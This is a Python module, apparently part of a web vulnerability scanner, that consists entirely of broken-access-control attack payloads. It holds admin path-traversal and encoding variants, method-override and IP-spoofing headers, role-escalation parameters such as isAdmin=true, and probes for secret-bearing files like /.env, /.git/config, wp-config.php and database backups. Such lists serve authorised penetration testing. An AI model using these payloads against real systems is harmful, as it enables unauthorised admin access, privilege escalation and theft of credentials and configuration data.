"""BAC (Broken Access Control) Standard Payloads"""
from typing import List

PATH_TRAVERSAL: List[str] = [
    "/admin", "/admin/", "/administrator", "/dashboard",
    "/api/admin", "/api/v1/admin", "/api/v2/admin",
    "/../admin", "/..%2fadmin", "/%2e%2e/admin",
    "/./admin", "/.//admin", "/admin/./",
    "/ADMIN", "/Admin", "/aDmIn",
    "/admin;", "/admin%00", "/admin%20",
    "/admin.json", "/admin.xml", "/admin/",
]

METHOD_BYPASS: List[str] = [
    "X-HTTP-Method-Override: PUT",
    "X-HTTP-Method-Override: DELETE",
    "X-HTTP-Method-Override: PATCH",
    "X-HTTP-Method: PUT",
    "X-Method-Override: DELETE",
    "_method=PUT", "_method=DELETE", "_method=PATCH",
    "X-HTTP-Method-Override: HEAD",  # Sometimes bypasses checks
]

HEADER_BYPASS: List[str] = [
    "X-Original-URL: /admin",
    "X-Rewrite-URL: /admin",
    "X-Custom-IP-Authorization: 127.0.0.1",
    "X-Forwarded-For: 127.0.0.1",
    "X-Remote-IP: 127.0.0.1",
    "X-Client-IP: 127.0.0.1",
    "X-Real-IP: 127.0.0.1",
    "X-Originating-IP: 127.0.0.1",
    "True-Client-IP: 127.0.0.1",
    "Client-IP: 127.0.0.1",
    "X-Forwarded: 127.0.0.1",
    "Forwarded-For: 127.0.0.1",
    "Forwarded: for=127.0.0.1",
]

ROLE_MANIPULATION: List[str] = [
    "role=admin", "role=administrator", "role=superuser",
    "isAdmin=true", "isAdmin=1", "admin=true", "admin=1",
    "access_level=9999", "access_level=admin",
    "user_type=administrator", "userType=admin",
    '{"role":"admin"}', '{"isAdmin":true}', '{"admin":1}',
    '{"privileges":["admin"]}', '{"groups":["administrators"]}',
]

ENDPOINT_DISCOVERY: List[str] = [
    "/api/users", "/api/v1/users", "/api/v2/users",
    "/api/admin/users", "/admin/api/users",
    "/api/internal/users", "/internal/api/users",
    "/graphql", "/graphql/console", "/graphiql",
    "/api/swagger.json", "/api/openapi.json", "/swagger.json",
    "/api/docs", "/api-docs", "/documentation",
    "/.git/config", "/.git/HEAD", "/.gitignore",
    "/.env", "/.env.local", "/.env.production",
    "/config.php", "/config.json", "/config.yaml",
    "/web.config", "/wp-config.php", "/settings.py",
    "/robots.txt", "/sitemap.xml", "/.htaccess",
    "/backup.zip", "/backup.sql", "/database.sql",
]

def get_all_payloads() -> List[str]:
    return PATH_TRAVERSAL + METHOD_BYPASS + HEADER_BYPASS + ROLE_MANIPULATION + ENDPOINT_DISCOVERY

__all__ = ['PATH_TRAVERSAL', 'METHOD_BYPASS', 'HEADER_BYPASS', 'ROLE_MANIPULATION', 'ENDPOINT_DISCOVERY', 'get_all_payloads']
